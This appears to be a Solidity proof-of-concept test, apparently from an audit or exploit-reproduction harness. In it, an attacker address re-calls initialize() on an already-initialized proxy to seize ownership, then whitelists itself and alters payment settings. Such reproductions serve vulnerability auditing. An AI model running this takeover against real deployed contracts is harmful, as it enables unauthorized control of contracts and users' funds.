// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA11CE);
        _attacker(attacker);

        // Attempt reinitializer(5) takeover on the already-initialized proxy.
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitializer takeover failed");

        // Only reachable if attacker became owner.
        vm.startPrank(attacker);
        blueprint.addWhitelistAddress(attacker);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.removePaymentAddress(address(mockToken));
        vm.stopPrank();

        assertTrue(blueprint.isWhitelistUser(attacker), "whitelist write failed");
    }
}
